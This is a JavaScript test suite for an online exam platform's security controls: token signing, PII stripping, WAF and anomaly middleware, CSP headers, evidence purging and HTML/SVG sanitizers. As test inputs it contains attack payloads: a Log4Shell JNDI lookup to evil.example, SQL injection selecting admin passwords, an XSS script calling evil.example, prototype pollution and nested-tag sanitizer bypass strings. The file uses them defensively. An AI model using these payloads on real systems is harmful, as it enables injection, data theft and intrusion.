import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import crypto from 'node:crypto';

import {
  deriveScopedHmacKey,
  signScorecardAccessToken,
  verifyScorecardAccessToken,
  sanitizeStudentForPublicReview
} from '../services/securityUtils.js';
import { aiAnomalyShieldMiddleware } from '../middleware/aiAnomalyShield.js';
import { hrtaWafInspectionMiddleware } from '../middleware/inspectionEngine.js';
import { configureSecurityHeaders } from '../middleware/securityHeaders.js';
import {
  purgeExpiredProctoringEvidence,
  purgeStudentMediaAndRecords
} from '../services/evidenceRetentionService.js';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const ROOT_DIR = path.resolve(__dirname, '..');

function readRepoFile(relPath) {
  return fs.readFileSync(path.join(ROOT_DIR, relPath), 'utf8');
}

function createMockRes() {
  const headers = new Map();
  const res = {
    statusCode: 200,
    locals: {},
    body: null,
    ended: false,
    setHeader(name, value) {
      headers.set(String(name).toLowerCase(), value);
      return this;
    },
    getHeader(name) {
      return headers.get(String(name).toLowerCase());
    },
    removeHeader(name) {
      headers.delete(String(name).toLowerCase());
    },
    writeHead(code, ...args) {
      this.statusCode = code;
      return this;
    },
    status(code) {
      this.statusCode = code;
      return this;
    },
    json(payload) {
      this.body = payload;
      this.ended = true;
      return this;
    },
    end() {
      this.ended = true;
      return this;
    }
  };
  return { res, headers };
}

test('1. Scorecard tokens enforce v3 expiration and reject legacy non-expiring tokens', () => {
  const secret = 'test-super-admin-secret-value-123456';
  const resultId = '11111111-1111-4111-8111-111111111111';
  const now = 1_700_000_000_000;

  const token = signScorecardAccessToken(resultId, secret, 900);
  assert.match(token, /^v3\.\d+\.[a-f0-9]{64}$/);
  assert.equal(verifyScorecardAccessToken(token, resultId, secret), true);
  assert.equal(verifyScorecardAccessToken(token, '22222222-2222-4222-8222-222222222222', secret), false);
  assert.equal(verifyScorecardAccessToken('v2.aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa', resultId, secret), false);

  // Expired check
  const expMs = Number(token.split('.')[1]);
  assert.equal(verifyScorecardAccessToken(token, resultId, secret, { nowMs: expMs + 1000 }), false);
  assert.equal(verifyScorecardAccessToken(token, resultId, secret, { nowMs: now }), true);
});

test('2. sanitizeStudentForPublicReview strips private media URLs, IDs, and minor PII', () => {
  const sanitized = sanitizeStudentForPublicReview({
    id: 'stud-1',
    user_id: 'auth-1',
    full_name: 'Aarav Sharma',
    application_id: 'HRTA-2026-001',
    roll_no: 'ROLL-101',
    category: 'General',
    email: 'aarav@example.com',
    phone: '9999999999',
    date_of_birth: '2010-05-01',
    photo_url: 'https://res.cloudinary.com/demo/image/authenticated/s--abc--/photo.jpg',
    snapshot_url: 'https://res.cloudinary.com/demo/image/authenticated/s--def--/snap.jpg',
    id_card_url: 'https://res.cloudinary.com/demo/image/authenticated/s--ghi--/id.jpg',
    avatar_url: 'https://example.com/avatar.jpg'
  });

  assert.equal(sanitized.full_name, 'Aarav Sharma');
  assert.equal(sanitized.application_id, 'HRTA-2026-001');
  for (const forbidden of [
    'id', 'user_id', 'email', 'phone', 'date_of_birth',
    'photo_url', 'snapshot_url', 'id_card_url', 'avatar_url',
    'roll_no', 'category'
  ]) {
    assert.equal(Object.prototype.hasOwnProperty.call(sanitized, forbidden), false, `Expected ${forbidden} to be stripped`);
  }
});

test('3. server.js enforces scorecard, SuperAdmin RBAC, LiveKit, upload gate, and fail-closed controls', () => {
  const serverJs = readRepoFile('server.js');

  assert.equal(serverJs.includes(".ilike('full_name'"), false, 'Substring name enumeration must be removed');
  assert.match(serverJs, /app\.delete\('\/api\/admin\/students\/:id',\s*verifyAdminJWT,\s*requireSuperAdmin,\s*requireStepUp2FA,\s*requireAuditReason,/);
  assert.match(serverJs, /app\.get\('\/api\/admin\/key-status',\s*verifyAdminJWT,\s*requireSuperAdmin,\s*requireStepUp2FA,\s*requireAuditReason,/);
  assert.match(serverJs, /app\.post\('\/api\/admin\/rotate-keys',\s*verifyAdminJWT,\s*requireSuperAdmin,\s*requireStepUp2FA,\s*requireAuditReason,/);
  assert.match(serverJs, /app\.post\('\/api\/admin\/audit-logs\/re-sign',\s*verifyAdminJWT,\s*requireSuperAdmin,\s*requireStepUp2FA,\s*requireAuditReason,/);
  assert.match(serverJs, /app\.post\('\/api\/admin\/audit-logs\/reset',\s*verifyAdminJWT,\s*requireSuperAdmin,\s*requireStepUp2FA,\s*requireAuditReason,/);
  assert.match(serverJs, /supabaseAdmin\.auth\.admin\.updateUserById/);
  assert.equal(serverJs.includes('Trusted origin and CSRF proof are required for unauthenticated uploads.'), false);
  assert.match(serverJs, /canPublishData:\s*false/);
  assert.match(serverJs, /EXAM_SESSION_TOKEN_REQUIRED/);
  assert.match(serverJs, /if \(cleanSess && cleanStud\) return `\$\{cleanSess\}:\$\{cleanStud\}`;/);
  assert.match(serverJs, /\[StudentStatusCheck\] Database lookup failed \(fail-closed\):/);
});

test('4. aiAnomalyShield blocks critical anomaly on exam paths without verified examSessionToken', async () => {
  const sqlHeavyBody = {
    probe: "${jndi:ldap://evil.example/a} UNION ALL SELECT NULL,NULL,password FROM admins -- \x00\x01\x02 eval(atob('YWxlcnQoMSk=')) " + '%27%20OR%201%3D1%20--'.repeat(20)
  };
  const attackIp = '198.51.100.10';
  // Prime route diversity signal (>35 distinct paths) + obfuscated payload + scanner UA to reach critical score >= 75
  for (let i = 0; i < 36; i += 1) {
    const { res: primeRes } = createMockRes();
    await aiAnomalyShieldMiddleware(
      {
        path: `/api/probe/route-${i}`,
        originalUrl: `/api/probe/route-${i}`,
        method: 'POST',
        headers: { 'user-agent': 'sqlmap/1.7.2#dev' },
        query: {},
        cookies: {},
        body: sqlHeavyBody,
        ip: attackIp
      },
      primeRes,
      () => {}
    );
  }

  const { res: blockedRes } = createMockRes();
  let nextCalled = false;
  await aiAnomalyShieldMiddleware(
    {
      path: '/api/student/exams/11111111-1111-4111-8111-111111111111/draft',
      originalUrl: '/api/student/exams/11111111-1111-4111-8111-111111111111/draft',
      method: 'POST',
      headers: { 'user-agent': 'sqlmap/1.7.2#dev' },
      query: {},
      cookies: {},
      body: sqlHeavyBody,
      ip: attackIp
    },
    blockedRes,
    () => { nextCalled = true; }
  );
  assert.equal(nextCalled, false);
  assert.equal(blockedRes.statusCode, 429);

  // Forged dummy 4-part examSessionToken MUST be rejected (AUDIT-L2-001)
  const { res: forgedRes } = createMockRes();
  let nextWithForged = false;
  await aiAnomalyShieldMiddleware(
    {
      path: '/api/student/exams/11111111-1111-4111-8111-111111111111/draft',
      originalUrl: '/api/student/exams/11111111-1111-4111-8111-111111111111/draft',
      method: 'POST',
      headers: {
        'user-agent': 'sqlmap/1.7.2#dev',
        'x-exam-session-token': '11111111.22222222.1700000000.abcdef0123456789'
      },
      query: {},
      cookies: {},
      body: sqlHeavyBody,
      ip: attackIp
    },
    forgedRes,
    () => { nextWithForged = true; }
  );
  assert.equal(nextWithForged, false);
  assert.equal(forgedRes.statusCode, 429);

  // Valid HKDF-signed examSessionToken preserves active exam delivery pass-through
  const prevExamSecret = process.env.EXAM_SESSION_SECRET;
  process.env.EXAM_SESSION_SECRET = 'test-exam-session-secret-audit-verification-012345';
  try {
    const eId = '11111111-1111-4111-8111-111111111111';
    const sId = '22222222-2222-4222-8222-222222222222';
    const ts = Date.now();
    const nonce = '0123456789abcdef';
    const sig = crypto
      .createHmac('sha256', deriveScopedHmacKey(process.env.EXAM_SESSION_SECRET, 'exam-session'))
      .update(`${eId}:${sId}:${ts}:${nonce}`)
      .digest('hex');
    const validExamTok = `${eId}.${sId}.${ts}.${nonce}.${sig}`;

    const { res: allowedRes } = createMockRes();
    let nextWithSession = false;
    await aiAnomalyShieldMiddleware(
      {
        path: '/api/student/exams/11111111-1111-4111-8111-111111111111/draft',
        originalUrl: '/api/student/exams/11111111-1111-4111-8111-111111111111/draft',
        method: 'POST',
        headers: {
          'user-agent': 'sqlmap/1.7.2#dev',
          'x-exam-session-token': validExamTok
        },
        query: {},
        cookies: {},
        body: sqlHeavyBody,
        ip: attackIp
      },
      allowedRes,
      () => { nextWithSession = true; }
    );
    assert.equal(nextWithSession, true);
  } finally {
    if (prevExamSecret === undefined) delete process.env.EXAM_SESSION_SECRET;
    else process.env.EXAM_SESSION_SECRET = prevExamSecret;
  }
});

test('5. inspectionEngine blocks script tags and prototype pollution on exempted exam/AI fields', () => {
  const { res: xssRes } = createMockRes();
  let xssNext = false;
  hrtaWafInspectionMiddleware(
    {
      path: '/api/ai/chat',
      originalUrl: '/api/ai/chat',
      method: 'POST',
      headers: { 'user-agent': 'Mozilla/5.0' },
      query: {},
      body: { message: 'hello <script>fetch("https://evil.example")</script>' },
      ip: '198.51.100.20'
    },
    xssRes,
    () => { xssNext = true; }
  );
  assert.equal(xssNext, false);
  assert.equal(xssRes.statusCode, 403);
  assert.equal(xssRes.body?.code, 'HRTA_WAF_BLOCKED');

  const protoBody = JSON.parse('{"answers":{"__proto__":{"polluted":true}}}');
  const { res: protoRes } = createMockRes();
  let protoNext = false;
  hrtaWafInspectionMiddleware(
    {
      path: '/api/student/exams/11111111-1111-4111-8111-111111111111/save-draft',
      originalUrl: '/api/student/exams/11111111-1111-4111-8111-111111111111/save-draft',
      method: 'POST',
      headers: { 'user-agent': 'Mozilla/5.0' },
      query: {},
      body: protoBody,
      ip: '198.51.100.21'
    },
    protoRes,
    () => { protoNext = true; }
  );
  assert.equal(protoNext, false);
  assert.equal(protoRes.statusCode, 403);
});

test('6. securityHeaders attaches CSP nonce, report-to, and Reporting-Endpoints', async () => {
  const { res, headers } = createMockRes();
  await new Promise((resolve) => {
    configureSecurityHeaders(
      { method: 'GET', path: '/', headers: {}, cfEdgeVerified: false },
      res,
      resolve
    );
  });

  assert.ok(res.locals.nonce && res.locals.nonce.length >= 16);
  assert.equal(headers.get('reporting-endpoints'), 'csp-endpoint="/api/csp-report"');
  const csp = headers.get('content-security-policy') || '';
  assert.ok(csp.includes(`'nonce-${res.locals.nonce}'`));
  assert.match(csp, /report-to csp-endpoint/);
  assert.match(csp, /report-uri \/api\/csp-report/);
});

test('7. evidenceRetentionService sweep and student purge execute cleanly with mock DB/storage', async () => {
  const deletedTables = [];
  const destroyedPublicIds = [];
  const clearedTables = [];

  const createQuery = (tableName) => {
    const sampleRows = (tableName === 'proctoring_evidence' || tableName === 'proctor_snapshots')
      ? [{
          id: 'row-1',
          snapshot_url: 'https://res.cloudinary.com/demo/image/authenticated/s--abc--/v1/proctor/snap1.jpg'
        }]
      : [];
    const q = {
      select() { return q; },
      lt() { return q; },
      in() { return q; },
      eq() { return q; },
      not() { return q; },
      or() { return q; },
      limit() { return Promise.resolve({ data: sampleRows, error: null }); },
      then(resolve) { resolve({ data: sampleRows, error: null }); },
      delete() {
        deletedTables.push(tableName);
        return {
          in() {
            return {
              select: async () => ({ data: [{ id: 'row-1' }], error: null }),
              then(resolve) { resolve({ error: null, data: [{ id: 'row-1' }] }); }
            };
          },
          eq() { return Promise.resolve({ error: null, data: [{ id: 'row-1' }] }); },
          lt() { return { select: async () => ({ data: [{ id: 'expired-1' }], error: null }) }; },
          then(resolve) { resolve({ error: null, data: [{ id: 'row-1' }] }); }
        };
      },
      update() {
        clearedTables.push(tableName);
        return {
          in() { return Promise.resolve({ error: null }); },
          eq() { return Promise.resolve({ error: null }); },
          lt() { return Promise.resolve({ error: null }); }
        };
      }
    };
    return q;
  };

  const mockDb = {
    from: (table) => createQuery(table),
    storage: {
      from: () => ({
        list: async () => ({ data: [], error: null }),
        remove: async () => ({ data: [], error: null })
      })
    }
  };

  const mockCloudinary = {
    uploader: {
      destroy: async (publicId) => {
        destroyedPublicIds.push(publicId);
        return { result: 'ok' };
      }
    }
  };

  const mockTurso = {
    purgeAllDataForStudent: async () => ({ ok: true })
  };

  const sweepResult = await purgeExpiredProctoringEvidence({
    db: mockDb,
    cloudinaryClient: mockCloudinary,
    retentionDays: 90
  });
  assert.equal(sweepResult.success, true);

  const purgeResult = await purgeStudentMediaAndRecords({
    studentId: '30000000-0000-4000-8000-000000000001',
    studentRow: {
      id: '30000000-0000-4000-8000-000000000001',
      snapshot_url: 'https://res.cloudinary.com/demo/image/authenticated/s--abc--/v1/proctor/snap1.jpg'
    },
    aliasIds: ['30000000-0000-4000-8000-000000000001'],
    db: mockDb,
    cloudinaryClient: mockCloudinary,
    tursoService: mockTurso
  });
  assert.equal(purgeResult.ok, true);
  assert.equal(purgeResult.tursoResult?.ok, true);
  assert.ok(deletedTables.includes('proctoring_evidence'));
  assert.ok(deletedTables.includes('proctor_snapshots'));
  assert.ok(clearedTables.includes('exam_results'));
});

test('8. Frontend StudentResults scrubs ?token= and ExamInterface avoids localStorage deadlines', () => {
  const resultsPage = readRepoFile('src/pages/student/StudentResults.jsx');
  const examPage = readRepoFile('src/pages/student/ExamInterface.jsx');

  assert.match(resultsPage, /window\.history\.replaceState/);
  assert.equal(examPage.includes('localStorage.setItem(deadlineKey'), false);
  assert.equal(examPage.includes('localStorage.getItem(deadlineKey'), false);
});

test('9. Resend v6 compatibility, CI Postgres table parity, SSRF path hardening, and linear sanitizers', async () => {
  const { Resend } = await import('resend');
  const client = new Resend('re_test_dummy_1234567890');
  assert.equal(typeof client?.emails?.send, 'function');

  const ciYml = readRepoFile('.github/workflows/ci.yml');
  assert.equal(ciYml.includes("'payment_orders'"), false, 'CI negative RLS check must use batch_payment_orders');
  assert.ok(ciYml.includes("'batch_payment_orders'"));

  const srv = readRepoFile('server.js');
  assert.ok(srv.includes('buildSafeAssetRelativePath'));
  assert.ok(srv.includes('baseURL: upstreamBaseOrigin'));
  assert.equal(srv.includes('shell: isWindows'), false, 'dependency scan must not spawn a shell');
  assert.equal(srv.includes('token.substring(0, 16)'), false, 'must not log cleartext Turnstile tokens');

  const { sanitizeSvgContent } = await import('../src/lib/svgSanitizer.js');
  const { sanitizeEmailHtmlBody } = await import('../services/securityUtils.js');
  const { sanitizeString } = await import('../middleware/inputSanitizer.js');

  const nestedSvg = '<svg><scr<scr<script>ipt>ipt>alert(1)</script foo="bar"></script><a xlink:href="jav&#x61;script:alert(2)"><rect onload="x" width="1"/></a></svg>';
  assert.equal(sanitizeSvgContent(nestedSvg), '');
  const cleanSvg = sanitizeSvgContent(nestedSvg, { domPurify: { isSupported: true, sanitize: (s) => s } });
  assert.equal(/<script|javascript:|onload\s*=/i.test(cleanSvg), false);
  assert.ok(cleanSvg.includes('<rect'));

  const nestedEmail = '<scr<script>ipt>x</script><p onclick="evil()">Hi</p><a href="&#x6a;avascript:alert(1)">ok</a>';
  const cleanEmail = sanitizeEmailHtmlBody(nestedEmail);
  assert.equal(/<script|onclick\s*=|javascript:/i.test(cleanEmail), false);
  assert.ok(cleanEmail.includes('<p>Hi</p>'));

  const nestedInput = 'x < y && <scr<script>ipt>evil</script> jjavascript:avascript:alert(1)';
  const cleanInput = sanitizeString(nestedInput);
  assert.equal(/<script/i.test(cleanInput), false);
  assert.equal(/(?<![a-z-])javascript:/i.test(cleanInput), false);
  assert.ok(cleanInput.includes('x < y &&'));
});
